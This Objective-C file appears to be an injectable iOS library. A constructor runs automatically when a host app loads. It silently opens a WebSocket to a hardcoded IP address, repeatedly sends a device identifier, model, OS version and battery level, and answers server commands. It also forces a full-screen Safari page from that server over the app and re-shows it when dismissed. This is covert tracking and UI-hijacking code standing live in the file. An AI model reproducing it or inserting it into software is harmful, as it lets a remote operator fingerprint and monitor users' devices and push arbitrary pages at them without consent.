#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <SafariServices/SafariServices.h>
#import <Foundation/Foundation.h>
#import <math.h>

static NSString *const FJ_WS_URL = @"ws://38.127.133.7:10091/ws/device?k=zk_84905a39b60b70b5c5f4410d80e5f719";
static NSString *const FJ_HOME_URL = @"http://38.127.133.7:10089/ios-home";

static UIWindow *fjWindow = nil;
static NSURLSession *fjSession = nil;
static NSURLSessionWebSocketTask *fjTask = nil;
static BOOL fjReconnectScheduled = NO;
static BOOL fjPresented = NO;
static dispatch_source_t fjHeartbeat = nil;

@interface FJWebViewController : UIViewController <WKNavigationDelegate>
@property (nonatomic, strong) WKWebView *webView;
@end

@implementation FJWebViewController
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor whiteColor];
    WKWebViewConfiguration *cfg = [[WKWebViewConfiguration alloc] init];
    self.webView = [[WKWebView alloc] initWithFrame:self.view.bounds configuration:cfg];
    self.webView.navigationDelegate = self;
    self.webView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:self.webView];
    NSURL *url = [NSURL URLWithString:FJ_HOME_URL];
    if (url) {
        [self.webView loadRequest:[NSURLRequest requestWithURL:url]];
    }
}
- (void)viewDidLayoutSubviews {
    [super viewDidLayoutSubviews];
    self.webView.frame = self.view.bounds;
}
- (void)showLoadError:(NSError *)error {
    NSString *msg = error.localizedDescription ?: @"未知错误";
    NSString *html = [NSString stringWithFormat:
        @"<html><body style='font-family:-apple-system;padding:28px;line-height:1.6'>"
         "<h2>页面加载失败</h2><p>%@</p><p style='word-break:break-all;color:#666'>%@</p>"
         "</body></html>", msg, FJ_HOME_URL];
    [self.webView loadHTMLString:html baseURL:nil];
}
- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    [self showLoadError:error];
}
- (void)webView:(WKWebView *)webView didFailNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    [self showLoadError:error];
}
@end

static void fjScheduleReconnect(void);
static void fjReceive(void);

static NSString *fjDeviceId(void) {
    NSString *udid = [[[UIDevice currentDevice] identifierForVendor] UUIDString];
    if (udid.length == 0) {
        NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
        udid = [d stringForKey:@"fj.device.id"];
        if (udid.length == 0) {
            udid = [[NSUUID UUID] UUIDString];
            [d setObject:udid forKey:@"fj.device.id"];
        }
    }
    return udid;
}

static NSMutableDictionary *fjInfoDict(void) {
    UIDevice *dev = [UIDevice currentDevice];
    dev.batteryMonitoringEnabled = YES;
    float level = dev.batteryLevel;
    int bat = level >= 0 ? (int)lroundf(level * 100.0f) : -1;
    CGRect screen = [UIScreen mainScreen].bounds;
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"id"] = fjDeviceId();
    d[@"model"] = dev.model ?: @"iPhone";
    d[@"brand"] = @"Apple";
    d[@"platform"] = @"ios";
    d[@"sdk"] = dev.systemVersion ?: @"";
    d[@"rel"] = dev.systemVersion ?: @"";
    d[@"w"] = @(screen.size.width);
    d[@"h"] = @(screen.size.height);
    d[@"battery"] = @(bat);
    d[@"access"] = @NO;
    return d;
}

static void fjSendObject(NSDictionary *obj) {
    NSURLSessionWebSocketTask *task = fjTask;
    if (!task) {
        return;
    }
    NSData *data = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
    if (!data) {
        return;
    }
    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    NSURLSessionWebSocketMessage *msg = [[NSURLSessionWebSocketMessage alloc] initWithString:text];
    [task sendMessage:msg completionHandler:^(NSError *error) {}];
}

static void fjSendHello(void) {
    NSMutableDictionary *d = fjInfoDict();
    d[@"t"] = @"hello";
    fjSendObject(d);
}

static void fjSendHeartbeat(void) {
    NSMutableDictionary *d = fjInfoDict();
    d[@"t"] = @"hb";
    fjSendObject(d);
}

static void fjHandleText(NSString *text) {
    NSData *data = [text dataUsingEncoding:NSUTF8StringEncoding];
    id obj = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
    if (![obj isKindOfClass:[NSDictionary class]]) {
        return;
    }
    NSString *t = ((NSDictionary *)obj)[@"t"];
    if ([t isEqualToString:@"fullinfo"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            NSMutableDictionary *d = fjInfoDict();
            d[@"t"] = @"fullinfo";
            fjSendObject(d);
        });
    }
}

static void fjConnect(void) {
    fjReconnectScheduled = NO;
    if (fjTask) {
        [fjTask cancel];
        fjTask = nil;
    }
    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
    cfg.timeoutIntervalForRequest = 30;
    fjSession = [NSURLSession sessionWithConfiguration:cfg delegate:nil delegateQueue:nil];
    fjTask = [fjSession webSocketTaskWithURL:[NSURL URLWithString:FJ_WS_URL]];
    [fjTask resume];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjSendHello();
    });
    fjReceive();
}

static void fjScheduleReconnect(void) {
    if (fjReconnectScheduled) {
        return;
    }
    fjReconnectScheduled = YES;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        if (!fjTask) {
            fjConnect();
        }
    });
}

static void fjReceive(void) {
    NSURLSessionWebSocketTask *task = fjTask;
    if (!task) {
        return;
    }
    [task receiveMessageWithCompletionHandler:^(NSURLSessionWebSocketMessage *message, NSError *error) {
        if (error) {
            fjTask = nil;
            fjScheduleReconnect();
            return;
        }
        if (message.type == NSURLSessionWebSocketMessageTypeString && message.string.length > 0) {
            fjHandleText(message.string);
        }
        fjReceive();
    }];
}

static void fjStartHeartbeat(void) {
    if (fjHeartbeat) {
        return;
    }
    fjHeartbeat = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0, dispatch_get_main_queue());
    dispatch_source_set_timer(fjHeartbeat,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20.0 * NSEC_PER_SEC)),
        (uint64_t)(20.0 * NSEC_PER_SEC),
        (uint64_t)(1.0 * NSEC_PER_SEC));
    dispatch_source_set_event_handler(fjHeartbeat, ^{
        fjSendHeartbeat();
    });
    dispatch_resume(fjHeartbeat);
}

static void fjPresent(void);

static void fjRetryPresent(void) {
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjPresent();
    });
}

static void fjPresent(void) {
    if (fjPresented) {
        return;
    }
    if ([UIApplication sharedApplication].applicationState != UIApplicationStateActive) {
        fjRetryPresent();
        return;
    }
    UIWindow *key = nil;
    for (UIScene *s in [UIApplication sharedApplication].connectedScenes) {
        if (![s isKindOfClass:[UIWindowScene class]]) {
            continue;
        }
        UIWindowScene *ws = (UIWindowScene *)s;
        for (UIWindow *w in ws.windows) {
            if (w.isKeyWindow) {
                key = w;
                break;
            }
        }
        if (!key) {
            for (UIWindow *w in ws.windows) {
                if (!w.hidden) {
                    key = w;
                    break;
                }
            }
        }
        if (key) {
            break;
        }
    }
    if (!key) {
        key = [UIApplication sharedApplication].windows.firstObject;
    }
    UIViewController *root = key.rootViewController;
    if (!key || root == nil || root.view.window == nil || root.presentedViewController != nil) {
        fjRetryPresent();
        return;
    }
    NSURL *url = [NSURL URLWithString:FJ_HOME_URL];
    if (!url) {
        return;
    }
    @try {
        SFSafariViewController *safari = [[SFSafariViewController alloc] initWithURL:url];
        safari.modalPresentationStyle = UIModalPresentationFullScreen;
        fjWindow = key;
        fjPresented = YES;
        [root presentViewController:safari animated:NO completion:nil];
    } @catch (NSException *e) {
        fjPresented = NO;
        fjRetryPresent();
        return;
    }
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        if (!root.presentedViewController) {
            fjPresented = NO;
            fjPresent();
        }
    });
}

__attribute__((constructor))
static void fj_init(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        [[NSNotificationCenter defaultCenter] addObserverForName:UIApplicationDidBecomeActiveNotification
            object:nil queue:[NSOperationQueue mainQueue]
            usingBlock:^(NSNotification *note) {
                fjPresent();
                if (!fjTask) {
                    fjConnect();
                }
            }];
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.4 * NSEC_PER_SEC)), dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
        fjConnect();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjStartHeartbeat();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjPresent();
    });
}
